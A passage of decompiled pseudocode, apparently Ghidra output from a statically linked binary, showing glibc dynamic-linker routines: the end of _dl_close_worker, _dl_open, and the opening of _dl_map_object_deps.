          ppVar31 = (pthread_mutex_t *)0x0;
          local_6a = 0;
          local_40 = (pthread_mutex_t *)((ulong)local_40 & 0xffffffffffffff00);
          local_48 = (pthread_mutex_t *)((ulong)local_48 & 0xffffffff00000000);
          uVar27 = 0xffffffff;
          ppVar26 = local_58;
          local_94 = uVar29;
          do {
            while( true ) {
              uVar29 = (uint)uVar27;
              puVar13 = *(undefined **)((long)ppVar12 + (long)ppVar31 * 8);
              uVar19 = (uint)ppVar31;
              if (*(pthread_mutex_t **)(puVar13 + 0x30) != ppVar17) {
                *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fc8f;
                __libc_assert_fail("imap->l_ns == nsid","dl-close.c",0xfe,"_dl_close_worker");
              }
              bVar8 = puVar13[0x354];
              if ((puVar13[0x355] & 4) != 0) break;
              if (((bVar8 & 3) != 2) || (puVar13[0x357] != '\0')) {
                *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fcae;
                __libc_assert_fail("imap->l_type == lt_loaded && !imap->l_nodelete_active",
                                   "dl-close.c",0x102,"_dl_close_worker");
              }
              if ((bVar8 & 0x10) != 0) {
                local_50 = (pthread_mutex_t *)CONCAT44(local_50._4_4_,uVar29);
                local_58 = ppVar12;
                local_40 = ppVar26;
                *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f4c5;
                _dl_catch_exception(0,_dl_call_fini,puVar13);
                bVar8 = puVar13[0x354];
                ppVar12 = local_58;
                ppVar26 = local_40;
                uVar29 = (uint)local_50;
              }
              puVar13[0x356] = puVar13[0x356] | 4;
              local_40 = (pthread_mutex_t *)CONCAT71(local_40._1_7_,1);
              local_48 = (pthread_mutex_t *)
                         CONCAT44(local_48._4_4_,((uint)local_48 + 1) - (uint)((bVar8 & 0x20) == 0))
              ;
              uVar27 = (ulong)uVar29;
              if (uVar19 < uVar29) {
                uVar27 = (ulong)ppVar31 & 0xffffffff;
              }
LAB_0046f2b9:
              uVar29 = (uint)uVar27;
              ppVar31 = (pthread_mutex_t *)((long)&(ppVar31->__data).__lock + 1);
              if (ppVar26 == ppVar31) goto LAB_0046f474;
            }
            if ((bVar8 & 3) != 2) goto LAB_0046f2b9;
            if (*(long *)(puVar13 + 0x2f8) == 0) {
              lVar28 = *(long *)(puVar13 + 0x400);
              if (lVar28 == 0) {
                ppVar21 = *(pthread_mutex_t **)(puVar13 + 0x3c8);
                uVar27 = 1;
                puVar20 = (undefined *)ppVar21->__align;
                local_50 = (pthread_mutex_t *)0x0;
                if (puVar20 == (undefined *)0x0) goto LAB_0046f440;
LAB_0046f31f:
                lVar28 = 8;
                bVar8 = 0;
                puVar15 = puVar20;
LAB_0046f361:
                do {
                  if (puVar13 + 0x308 != puVar15) {
                    if (*(pthread_mutex_t **)(puVar15 + -0x2c8) != ppVar17) {
                      *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fccd;
                      __libc_assert_fail("tmap->l_ns == nsid","dl-close.c",0x149,"_dl_close_worker")
                      ;
                    }
                    if (*(int *)(puVar15 + 300) != -1) {
                      puVar15 = *(undefined **)((long)ppVar21 + lVar28);
                      bVar8 = 1;
                      lVar28 = lVar28 + 8;
                      if (puVar15 == (undefined *)0x0) break;
                      goto LAB_0046f361;
                    }
                  }
                  puVar15 = *(undefined **)((long)ppVar21 + lVar28);
                  uVar27 = uVar27 + 1;
                  lVar28 = lVar28 + 8;
                } while (puVar15 != (undefined *)0x0);
                if (bVar8 == 0) {
                  if (local_50 != (pthread_mutex_t *)0x0) goto LAB_0046f4e8;
                }
                else {
                  local_68 = (pthread_mutex_t *)(puVar13 + 0x3a0);
                  local_78 = (pthread_mutex_t *)puVar20;
                  if ((ppVar21 == local_68) || (local_60 = 4, local_58 = local_68, 3 < uVar27)) {
                    local_60 = *(ulong *)(puVar13 + 0x3c0);
                    __size = local_60 * 8;
                    local_70 = CONCAT31(local_70._1_3_,bVar8);
                    local_b0 = ppVar12;
                    local_a8 = ppVar26;
                    local_a0 = ppVar21;
                    local_98 = uVar29;
                    *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f574;
                    local_58 = (pthread_mutex_t *)malloc(__size);
                    ppVar21 = local_a0;
                    ppVar12 = local_b0;
                    ppVar26 = local_a8;
                    uVar29 = local_98;
                    bVar8 = (byte)local_70;
                    if (local_58 == (pthread_mutex_t *)0x0) {
                      *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f5c0;
                      _dl_signal_error(0xc,"dlclose",0,"cannot create scope list");
                    }
                  }
                  lVar28 = 0;
                  ppuVar16 = (undefined **)(ppVar21->__size + 8);
                  ppVar24 = local_50;
                  do {
                    while ((ppuVar2 = (undefined **)((long)local_58 + lVar28 * 8),
                           (pthread_mutex_t *)(puVar13 + 0x308) != local_78 &&
                           (*(int *)((long)local_78 + 300) != -1))) {
                      if (ppVar24 != (pthread_mutex_t *)0x0) {
                        *ppuVar2 = (undefined *)ppVar24;
                        lVar28 = lVar28 + 1;
                        ppVar24 = (pthread_mutex_t *)0x0;
                      }
                      local_78 = (pthread_mutex_t *)*ppuVar16;
                      ppuVar16 = ppuVar16 + 1;
                      if (local_78 == (pthread_mutex_t *)0x0) goto LAB_0046f409;
                    }
                    *ppuVar2 = (undefined *)local_78;
                    lVar28 = lVar28 + 1;
                    local_78 = (pthread_mutex_t *)*ppuVar16;
                    ppuVar16 = ppuVar16 + 1;
                  } while (local_78 != (pthread_mutex_t *)0x0);
LAB_0046f409:
                  *(undefined **)((long)local_58 + lVar28 * 8) = (undefined *)0x0;
                  *(pthread_mutex_t **)(puVar13 + 0x3c8) = local_58;
                  local_78 = ppVar26;
                  local_70 = uVar19;
                  if (ppVar21 != local_68) {
                    local_58 = (pthread_mutex_t *)CONCAT44(local_58._4_4_,uVar29);
                    local_68 = ppVar12;
                    local_50 = ppVar26;
                    *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f5d4;
                    iVar10 = _dl_scope_free();
                    ppVar12 = local_68;
                    ppVar26 = local_50;
                    uVar29 = (uint)local_58;
                    bVar8 = local_6a & iVar10 == 0;
                  }
                  local_6a = bVar8;
                  *(ulong *)(puVar13 + 0x3c0) = local_60;
                }
              }
              else {
                if (*(long *)(lVar28 + 8) == 0) {
                  lVar22 = 0x10;
                  uVar11 = 1;
                }
                else {
                  uVar27 = 1;
                  do {
                    iVar10 = (int)uVar27;
                    uVar11 = iVar10 + 1;
                    uVar27 = (ulong)uVar11;
                  } while (*(long *)(lVar28 + uVar27 * 8) != 0);
                  lVar22 = (ulong)(iVar10 + 2) << 3;
                }
                *(uint *)(puVar13 + 0x300) = uVar11;
                uVar27 = 2;
                local_50 = (pthread_mutex_t *)(puVar13 + 0x2f8);
                ppVar21 = *(pthread_mutex_t **)(puVar13 + 0x3c8);
                *(long *)(puVar13 + 0x2f8) = lVar28 + lVar22;
                puVar20 = (undefined *)ppVar21->__align;
                if (puVar20 != (undefined *)0x0) goto LAB_0046f31f;
LAB_0046f4e8:
                *(undefined8 *)(puVar13 + 0x2f8) = 0;
                *(undefined4 *)(puVar13 + 0x300) = 0;
              }
            }
            else {
              ppVar21 = *(pthread_mutex_t **)(puVar13 + 0x3c8);
              local_50 = (pthread_mutex_t *)0x0;
              uVar27 = 1;
              puVar20 = (undefined *)ppVar21->__align;
              if (puVar20 != (undefined *)0x0) goto LAB_0046f31f;
            }
LAB_0046f440:
            if ((*(long *)(puVar13 + 0x318) != 0) &&
               (*(int *)(*(long *)(puVar13 + 0x318) + 0x424) != -1)) {
              *(undefined8 *)(puVar13 + 0x318) = 0;
            }
            if (uVar19 < uVar29) {
              uVar29 = uVar19;
            }
            uVar27 = (ulong)uVar29;
            ppVar31 = (pthread_mutex_t *)((long)&(ppVar31->__data).__lock + 1);
          } while (ppVar26 != ppVar31);
LAB_0046f474:
          uVar19 = local_94;
          if ((char)local_40 != '\0') {
            local_58 = (pthread_mutex_t *)CONCAT44(local_58._4_4_,uVar29);
            local_50 = ppVar17;
            *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f672;
            ppVar17 = (pthread_mutex_t *)_dl_debug_update(ppVar17);
            local_78 = ppVar17;
            *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f683;
            _dl_debug_change_state(ppVar17,2);
            cVar9 = __libc_single_threaded;
            uVar30 = (uint)local_58;
            if ((uint)local_48 == 0) {
              if ((__libc_single_threaded == '\0') &&
                 ((local_6a != 0 ||
                  ((_dl_scope_free_list != (long *)0x0 && (*_dl_scope_free_list != 0)))))) {
LAB_0046f6ba:
                local_48 = (pthread_mutex_t *)CONCAT44(local_48._4_4_,(uint)local_58);
                *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f6c7;
                __thread_gscope_wait();
                ppVar17 = local_50;
                plVar3 = _dl_scope_free_list;
                uVar30 = (uint)local_48;
                local_50 = ppVar17;
                if (_dl_scope_free_list != (long *)0x0) {
                  lVar28 = *_dl_scope_free_list;
                  ppVar26 = local_50;
                  while (local_50 = ppVar17, lVar28 != 0) {
                    *plVar3 = lVar28 + -1;
                    pvVar33 = (void *)plVar3[lVar28];
                    local_50 = ppVar26;
                    *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f6fc;
                    free(pvVar33);
                    ppVar26 = local_50;
                    lVar28 = *plVar3;
                  }
                }
              }
            }
            else {
              plVar3 = (long *)(&PTR_PTR_004adc90)[(local_90 + (long)local_50) * 4];
              uVar29 = *(uint *)(plVar3 + 1);
              do {
                uVar11 = uVar29;
                if (uVar11 == 0) goto LAB_0046fbd9;
                lVar28 = *plVar3;
                uVar29 = uVar11 - 1;
              } while ((*(byte *)(*(long *)(lVar28 + (ulong)(uVar11 - 1) * 8) + 0x356) & 4) != 0);
              if (*(uint *)(plVar3 + 1) != (uint)local_48 + uVar11) {
                uVar32 = (ulong)uVar11;
                uVar27 = 0;
                uVar11 = 0;
                do {
                  lVar22 = *(long *)(lVar28 + uVar27 * 8);
                  if ((*(byte *)(lVar22 + 0x356) & 4) == 0) {
                    if (uVar11 != (uint)uVar27) {
                      *(long *)(lVar28 + (ulong)uVar11 * 8) = lVar22;
                    }
                    uVar11 = uVar11 + 1;
                  }
                  uVar27 = uVar27 + 1;
                } while (uVar32 != uVar27);
              }
LAB_0046fbd9:
              *(uint *)(plVar3 + 1) = uVar11;
              if (cVar9 == '\0') goto LAB_0046f6ba;
            }
            local_48 = (pthread_mutex_t *)CONCAT44(local_48._4_4_,uVar30);
            *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f71f;
            pthread_mutex_lock((pthread_mutex_t *)_dl_load_tls_lock);
            *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f72b;
            pthread_mutex_lock((pthread_mutex_t *)_dl_load_write_lock);
            ppVar17 = local_50;
            uVar29 = (uint)local_48;
            if ((uint)local_48 < uVar19) {
              uVar27 = (ulong)local_48 & 0xffffffff;
              local_60 = local_60 & 0xffffffffffffff00;
              local_50 = (pthread_mutex_t *)0x0;
              ppuVar16 = (undefined **)((long)ppVar12 + uVar27 * 8);
              lVar28 = local_90 + (long)ppVar17;
              local_48 = ppVar17;
              local_58 = (pthread_mutex_t *)(lVar28 * 0x20 + 0x4adca8);
              local_68 = (pthread_mutex_t *)(&_dl_ns + lVar28 * 4);
              ppVar17 = (pthread_mutex_t *)0x0;
              do {
                while (puVar13 = *ppuVar16, (puVar13[0x355] & 4) != 0) {
                  ppuVar16 = ppuVar16 + 1;
                  if (ppuVar16 ==
                      (undefined **)(ppVar12->__size + (((uVar19 - 1) - uVar29) + uVar27) * 8 + 8))
                  goto LAB_0046f915;
                }
                bVar8 = puVar13[0x354];
                if ((bVar8 & 3) != 2) {
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fd5b;
                  __libc_assert_fail("imap->l_type == lt_loaded","dl-close.c",0x1f0,
                                     "_dl_close_worker");
                }
                ppVar26 = ppVar17;
                ppVar31 = _dl_tls_static_used;
                if (*(long *)(puVar13 + 0x470) != 0) {
                  if (_dl_tls_dtv_slotinfo_list != 0) {
                    uVar5 = *(undefined8 *)(puVar13 + 0x490);
                    *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fa68;
                    cVar9 = remove_slotinfo(uVar5,_dl_tls_dtv_slotinfo_list,0,bVar8 >> 4 & 1);
                    if (cVar9 == '\0') {
                      _dl_tls_max_dtv_idx = _dl_tls_static_nelem;
                    }
                  }
                  ppVar21 = *(pthread_mutex_t **)(puVar13 + 0x488);
                  local_60 = CONCAT71(local_60._1_7_,(char)local_40);
                  ppVar31 = _dl_tls_static_used;
                  if ((undefined1 *)0x1 < (undefined1 *)((long)&(ppVar21->__data).__lock + 1U)) {
                    if ((local_50 == (pthread_mutex_t *)0x0) || (ppVar21 == local_50)) {
                      local_50 = (pthread_mutex_t *)((long)ppVar21 - *(long *)(puVar13 + 0x470));
                      if (ppVar17 == (pthread_mutex_t *)0x0) {
                        ppVar17 = ppVar21;
                      }
                      local_60 = CONCAT71(local_60._1_7_,(char)local_40);
                      ppVar26 = ppVar17;
                    }
                    else {
                      ppVar24 = (pthread_mutex_t *)((long)ppVar21 - *(long *)(puVar13 + 0x470));
                      ppVar26 = ppVar21;
                      if (ppVar24 != ppVar17) {
                        if (_dl_tls_static_used == ppVar17) {
                          _dl_tls_static_used = local_50;
                          ppVar31 = _dl_tls_static_used;
                          local_50 = ppVar24;
                        }
                        else {
                          ppVar26 = ppVar17;
                          ppVar31 = ppVar24;
                          if ((ppVar21 != _dl_tls_static_used) &&
                             (ppVar31 = _dl_tls_static_used, ppVar17 < ppVar21)) {
                            ppVar26 = ppVar21;
                            local_50 = ppVar24;
                          }
                        }
                      }
                    }
                  }
                }
                _dl_tls_static_used = ppVar31;
                ppVar17 = local_58;
                if (local_69 != '\0') {
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f9da;
                  pthread_mutex_lock(ppVar17);
                  ppVar17 = local_58;
                  puVar18 = (undefined4 *)local_68[2].__align;
                  if ((puVar18 != (undefined4 *)0x0) &&
                     (*(undefined **)((long)local_68 + 0x58) != (undefined *)0x0)) {
                    puVar23 = puVar18 + (long)*(undefined **)((long)local_68 + 0x58) * 8;
                    do {
                      if ((*(long *)(puVar18 + 2) != 0) && (*(undefined **)(puVar18 + 6) == puVar13)
                         ) {
                        *(undefined8 *)(puVar18 + 2) = 0;
                        *puVar18 = 0;
                        *(undefined **)((long)local_68 + 0x60) =
                             *(undefined **)((long)local_68 + 0x60) + -1;
                      }
                      puVar18 = puVar18 + 8;
                    } while (puVar23 != puVar18);
                  }
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f9f0;
                  pthread_mutex_unlock(ppVar17);
                }
                *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f7f1;
                _dl_unmap(puVar13);
                if (local_48 != (pthread_mutex_t *)0x0) {
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fd3c;
                  __libc_assert_fail("nsid == LM_ID_BASE","dl-close.c",0x27e,"_dl_close_worker");
                }
                lVar28 = *(long *)(puVar13 + 0x20);
                if (lVar28 == 0) {
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fd1d;
                  __libc_assert_fail("imap->l_prev != NULL","dl-close.c",0x27f,"_dl_close_worker");
                }
                lVar22 = *(long *)(puVar13 + 0x18);
                _DAT_004adc88 = _DAT_004adc88 + -1;
                *(long *)(lVar28 + 0x18) = lVar22;
                if (lVar22 != 0) {
                  *(long *)(lVar22 + 0x20) = lVar28;
                }
                *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f829;
                _dl_find_object_dlclose(puVar13);
                pvVar33 = *(void **)(puVar13 + 800);
                *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f835;
                free(pvVar33);
                pvVar33 = *(void **)(puVar13 + 0x388);
                if (pvVar33 != (void *)0xffffffffffffffff) {
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f847;
                  free(pvVar33);
                }
                pvVar33 = *(void **)(puVar13 + 0x408);
                *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f853;
                free(pvVar33);
                if (((byte)_dl_debug_mask & 0x40) != 0) {
                  uVar5 = *(undefined8 *)(puVar13 + 0x30);
                  uVar6 = *(undefined8 *)(puVar13 + 8);
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fb18;
                  _dl_debug_printf("\nfile=%s [%lu];  destroying link map\n",uVar6,uVar5);
                }
                pvVar33 = *(void **)(puVar13 + 8);
                *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f869;
                free(pvVar33);
                pvVar33 = *(void **)(puVar13 + 0x38);
                do {
                  while (pvVar4 = *(void **)((long)pvVar33 + 8), *(int *)((long)pvVar33 + 0x10) != 0
                        ) {
                    pvVar33 = pvVar4;
                    if (pvVar4 == (void *)0x0) goto LAB_0046f89d;
                  }
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f898;
                  free(pvVar33);
                  pvVar33 = pvVar4;
                } while (pvVar4 != (void *)0x0);
LAB_0046f89d:
                pvVar33 = *(void **)(puVar13 + 0x400);
                *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f8a9;
                free(pvVar33);
                puVar20 = *(undefined **)(puVar13 + 0x3c8);
                if (puVar20 != puVar13 + 0x3a0) {
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f8c1;
                  free(puVar20);
                }
                if ((puVar13[0x355] & 0x10) != 0) {
                  pvVar33 = *(void **)(puVar13 + 0x2e0);
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f9cc;
                  free(pvVar33);
                }
                pvVar33 = *(void **)(puVar13 + 0x368);
                if (pvVar33 != (void *)0xffffffffffffffff) {
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f8e1;
                  free(pvVar33);
                }
                pvVar33 = *(void **)(puVar13 + 0x3f0);
                if (pvVar33 != (void *)0xffffffffffffffff) {
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f8f3;
                  free(pvVar33);
                }
                if (_dl_initfirst == puVar13) {
                  _dl_initfirst = (undefined *)0x0;
                }
                ppuVar16 = ppuVar16 + 1;
                *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f90c;
                free(puVar13);
                ppVar17 = ppVar26;
              } while (ppuVar16 !=
                       (undefined **)(ppVar12->__size + (((uVar19 - 1) - uVar29) + uVar27) * 8 + 8))
              ;
LAB_0046f915:
              local_40 = local_48;
              *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f929;
              pthread_mutex_unlock((pthread_mutex_t *)_dl_load_write_lock);
              if ((char)local_60 != '\0') {
                lVar28 = _dl_tls_generation + 1;
                if (lVar28 == 0) {
                  *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fcfe;
                  _dl_fatal_printf(
                                  "TLS generation counter wrapped!  Please report as described in <http://www.debian.org/Bugs/>.\n"
                                  );
                }
                _dl_tls_generation = lVar28;
                if (_dl_tls_static_used == ppVar17) {
                  _dl_tls_static_used = local_50;
                }
              }
            }
            else {
              local_40 = local_50;
              *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46fd6b;
              pthread_mutex_unlock((pthread_mutex_t *)_dl_load_write_lock);
            }
            *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f96f;
            pthread_mutex_unlock((pthread_mutex_t *)_dl_load_tls_lock);
            ppVar17 = local_78;
            *(undefined8 *)(puVar25 + lVar7 + -8) = 0x46f97a;
            _dl_debug_change_state(ppVar17);
            ppVar17 = local_40;
            if (((&_dl_ns)[(local_90 + (long)local_40) * 4] == (undefined *)0x0) &&
               ((pthread_mutex_t *)((long)_dl_nns + -1) == local_40)) {
              _dl_nns = local_40;
            }
          }
        }
        if (dl_close_state_2 != 2) {
          dl_close_state_2 = 0;
          return;
        }
        param_1 = 0;
        puVar25 = local_80;
      } while( true );
    }
    dl_close_state_2 = 2;
  }
  if (((byte)_dl_debug_mask & 0x40) != 0) {
    _dl_debug_printf("\nclosing file=%s; direct_opencount=%u\n",*(undefined8 *)(param_1 + 8),iVar10)
    ;
  }
  return;
}

// ---- _dl_open @ 00471130 ----

long _dl_open(ulong param_1,uint param_2,undefined8 param_3,long param_4,undefined4 param_5,
             undefined8 param_6,undefined8 param_7)

{
  uint uVar1;
  long lVar2;
  undefined1 local_a8 [8];
  long local_a0;
  ulong local_88;
  uint local_80;
  undefined8 local_78;
  long local_70;
  long local_68;
  undefined4 local_60;
  char local_5c;
  undefined4 local_58;
  undefined8 local_50;
  undefined8 local_48;
  
  if ((param_2 & 3) != 0) {
    pthread_mutex_lock((pthread_mutex_t *)_dl_load_lock);
    if (param_4 == -1) {
      pthread_mutex_unlock((pthread_mutex_t *)_dl_load_lock);
      _dl_signal_error(0x16,param_1,0,"no more namespaces available for dlmopen()");
    }
    if ((param_4 + 2U & 0xfffffffffffffffd) != 0) {
      _dl_signal_error(0x16,param_1,0,"invalid target namespace in dlmopen()");
    }
    local_70 = 0;
    local_48 = param_7;
    local_88 = param_1;
    local_80 = param_2;
    local_78 = param_3;
    local_68 = param_4;
    local_58 = param_5;
    local_50 = param_6;
    uVar1 = _dl_catch_exception(local_a8,dl_open_worker,&local_88);
    _dl_unload_cache();
    if (-1 < local_68) {
      *(undefined4 *)(&DAT_004adc9c + local_68 * 0xa0) = local_60;
    }
    if (local_a0 == 0) {
      lVar2 = _dl_debug_update();
      if (*(int *)(lVar2 + 0x18) == 0) {
        pthread_mutex_unlock((pthread_mutex_t *)_dl_load_lock);
        return local_70;
      }
      __libc_assert_fail("r_state == RT_CONSISTENT","dl-open.c",0x3a3,"_dl_open");
    }
    if (local_5c == '\0') {
      *(undefined8 *)(&DAT_004adca0 + local_68 * 0xa0) = 0;
    }
    if (local_70 != 0) {
      _dl_close_worker(local_70,1);
    }
    pthread_mutex_unlock((pthread_mutex_t *)_dl_load_lock);
    param_1 = (ulong)uVar1;
    _dl_signal_exception(param_1,local_a8,0);
  }
  _dl_signal_error(0x16,param_1,0,"invalid mode for dlopen()");
}

// ---- _dl_map_object_deps @ 00473bc0 ----

void _dl_map_object_deps(long *param_1,long *param_2,uint param_3,undefined4 param_4,uint param_5)

{
  byte bVar1;
  short sVar2;
  long lVar3;
  uint *puVar4;
  int iVar5;
  char cVar6;
  int iVar7;
  undefined8 *__src;
  size_t sVar8;
  char *pcVar9;
  long *plVar10;
  uint *puVar11;
  uint *puVar12;
  ulong uVar13;
  ulong uVar14;
  long *plVar15;
  uint uVar16;
  undefined4 *puVar17;
  ulong uVar18;
  long *plVar19;
  long *plVar20;
  long lVar21;
  undefined1 *puVar22;
  undefined1 *puVar23;
  undefined1 *puVar24;
  long *plVar25;
  uint *__src_00;
  undefined4 uVar26;
  uint uVar27;
  ulong *puVar28;
  uint uVar29;
  char *pcVar30;
  long in_FS_OFFSET;
  bool bVar31;
  undefined1 auStack_508 [8];
  size_t local_500;
  long *local_4f8 [2];
  long *local_4e8;
  int local_4e0;
  uint local_4dc;
  long *local_4d8;
  long *local_4d0;
  long *local_4c8;
  uint *local_4c0;
  size_t local_4b8;
  long *local_4b0;
  long *local_4a8;
  long *local_4a0;
  undefined1 local_498 [8];
  long local_490;
  long *local_478;
  undefined4 local_470;
  uint local_46c;
  long *local_468;
  char *local_460;
  long local_458;
  long *local_448;
  undefined8 local_440;
  long local_438 [129];
  
  lVar21 = -((ulong)(param_3 + 2) * 0x18 + 0x17 & 0xfffffffffffffff0);
  puVar24 = auStack_508 + lVar21;
  bVar1 = *(byte *)((long)param_1 + 0x354);
  plVar19 = (long *)((long)&local_500 + lVar21);
  *(int *)plVar19 = 0;
  *(long **)((long)local_4f8 + lVar21) = param_1;
  *(undefined4 **)((long)local_4f8 + lVar21 + 8) = (undefined4 *)((long)&local_4e8 + lVar21);
  *(byte *)((long)param_1 + 0x354) = bVar1 & 0x3f | 0x40;
  if (param_3 == 0) {
    local_4c0._0_4_ = 1;
    plVar10 = param_1;
    local_4a8 = plVar19;
  }
  else {
    local_4c0._0_4_ = param_3 + 1;
    uVar13 = 1;
    puVar17 = (undefined4 *)((long)&local_4e8 + lVar21);
    do {
      uVar27 = (uint)uVar13;
      uVar13 = (ulong)(uVar27 + 1);
      lVar3 = *param_2;
      *puVar17 = 0;
      param_2 = param_2 + 1;
      *(long *)(puVar17 + 2) = lVar3;
      *(long **)(puVar17 + 4) = plVar19 + uVar13 * 3;
      *(byte *)(lVar3 + 0x354) = *(byte *)(lVar3 + 0x354) & 0x3f | 0x40;
      puVar17 = puVar17 + 6;
    } while (param_3 != uVar27);
    plVar10 = *(long **)((long)local_4f8 + lVar21);
    local_4a8 = plVar19 + (ulong)param_3 * 3;
  }
  local_4e8 = local_438;
  local_440 = 0x400;
  local_4a8[2] = 0;
  local_4e0 = *(int *)(in_FS_OFFSET + -0x10);
  *(undefined4 *)(in_FS_OFFSET + -0x10) = 0;
  local_4c8 = (long *)CONCAT44(local_4c8._4_4_,param_4);
  local_4f8[1] = plVar19;
  local_4dc = param_5;
  local_4d8 = param_1;
  local_448 = local_4e8;
  do {
    lVar21 = plVar10[0x5f];
    *(int *)plVar19 = 1;
    if (lVar21 == 0) {
      plVar25 = (long *)0x0;
      if (((plVar10[0x80] == 0) && (local_4d8 != plVar10)) &&
         (sVar2 = *(short *)((long)plVar10 + 0x2f2), sVar2 != 0)) {
        local_4a0 = plVar19;
        *(undefined8 *)(puVar24 + -8) = 0x474707;
        cVar6 = __libc_scratch_buffer_set_array_size(&local_448,sVar2,8);
        plVar25 = local_448;
        plVar19 = local_4a0;
        if (cVar6 == '\0') {
          lVar21 = local_4d8[1];
          *(undefined8 *)(puVar24 + -8) = 0x474aac;
          _dl_signal_error(0xc,lVar21,0,"cannot allocate dependency buffer");
        }
      }
    }
    else {
      plVar25 = (long *)0x0;
    }
    if (((plVar10[9] != 0) || (plVar10[0x44] != 0)) || (uVar27 = 0, plVar10[0x42] != 0)) {
      local_468 = *(long **)(plVar10[0xd] + 8);
      if ((*(byte *)((long)plVar10 + 0x356) & 0x20) != 0) {
        local_468 = (long *)((long)local_468 + *plVar10);
      }
      local_470 = local_4c8._0_4_;
      puVar28 = (ulong *)plVar10[2];
      local_46c = local_4dc;
      uVar13 = *puVar28;
      local_478 = plVar10;
      if (uVar13 == 0) {
        uVar27 = 0;
      }
      else {
        uVar27 = 0;
        puVar22 = puVar24;
        local_4f8[0] = plVar19;
        local_4d0 = plVar19;
        local_4b0 = plVar25;
        local_4a0 = local_468;
        do {
          while (puVar24 = puVar22, uVar13 != 1) {
            puVar23 = puVar22;
            if ((uVar13 & 0xfffffffffffffffd) == 0x7ffffffd) {
              pcVar30 = (char *)((long)local_4a0 + puVar28[1]);
              *(undefined8 *)(puVar22 + -8) = 0x474053;
              sVar8 = _dl_dst_count(pcVar30);
              pcVar9 = pcVar30;
              if (sVar8 != 0) {
                if (__libc_enable_secure != 0) goto LAB_00474aac;
                local_4b8 = sVar8;
                *(undefined8 *)(puVar22 + -8) = 0x47407b;
                sVar8 = strlen(pcVar30);
                pcVar9 = (char *)plVar10[0x71];
                if (pcVar9 == (char *)0x0) {
                  if (*(char *)plVar10[1] != '\0') goto LAB_00474b0f;
                  local_500 = sVar8;
                  *(undefined8 *)(puVar22 + -8) = 0x4748ea;
                  pcVar9 = (char *)_dl_get_origin();
                  plVar10[0x71] = (long)pcVar9;
                  sVar8 = local_500;
                  if ((char *)0xfffffffffffffffd < pcVar9 + -1) goto LAB_00474932;
                  *(undefined8 *)(puVar22 + -8) = 0x47491f;
                  uVar13 = strlen(pcVar9);
                  sVar8 = local_500;
                }
                else if (pcVar9 == (char *)0xffffffffffffffff) {
LAB_00474932:
                  uVar13 = 0;
                }
                else {
                  local_500 = sVar8;
                  *(undefined8 *)(puVar22 + -8) = 0x4740b2;
                  uVar13 = strlen(pcVar9);
                  sVar8 = local_500;
                }
                uVar18 = _dl_platformlen;
                if (_dl_platformlen < 0x14) {
                  uVar18 = 0x14;
                }
                if (uVar13 <= uVar18) {
                  uVar13 = uVar18;
                }
                lVar21 = -(sVar8 + 0x17 + (uVar13 - 4) * local_4b8 & 0xfffffffffffffff0);
                puVar24 = puVar22 + lVar21;
                *(undefined8 *)(puVar22 + lVar21 + -8) = 0x474102;
                pcVar9 = (char *)_dl_dst_substitute(plVar10,pcVar30,
                                                    (ulong)(puVar22 + lVar21 + 0xf) &
                                                    0xfffffffffffffff0);
                if (*pcVar9 == '\0') {
                  if (*puVar28 == 0x7ffffffd) {
                    *(undefined8 *)(puVar22 + lVar21 + -8) = 0x474b41;
                    _dl_signal_error(0,pcVar30,0,"empty dynamic string token substitution");
                  }
                  goto LAB_00474120;
                }
              }
              local_460 = pcVar9;
              if (((byte)_dl_debug_mask & 1) != 0) {
                pcVar30 = (char *)plVar10[1];
                if ((*pcVar30 == '\0') && (pcVar30 = *(char **)_dl_argv, pcVar30 == (char *)0x0)) {
                  pcVar30 = "<main program>";
                }
                *(undefined8 *)(puVar24 + -8) = 0x474a66;
                _dl_debug_printf("load auxiliary object=%s requested by file=%s\n",pcVar9,pcVar30);
              }
              *(undefined8 *)(puVar24 + -8) = 0x474756;
              iVar7 = _dl_catch_exception(local_498,openaux,&local_478);
              if (local_490 != 0) {
                if (*puVar28 == 0x7ffffffd) {
                  *(undefined8 *)(puVar24 + -8) = 0x474a81;
                  _dl_exception_free(local_498);
                  puVar23 = puVar24;
                  goto LAB_00473fa4;
                }
                goto LAB_00474168;
              }
              puVar23 = puVar24 + -0x20;
              lVar21 = local_4d0[1];
              plVar19 = (long *)((ulong)(puVar24 + -0x11) & 0xfffffffffffffff0);
              *plVar19 = *local_4d0;
              plVar19[1] = lVar21;
              plVar19[2] = local_4d0[2];
              *(int *)local_4d0 = 0;
              local_4d0[1] = local_458;
              if (local_4b0 != (long *)0x0) {
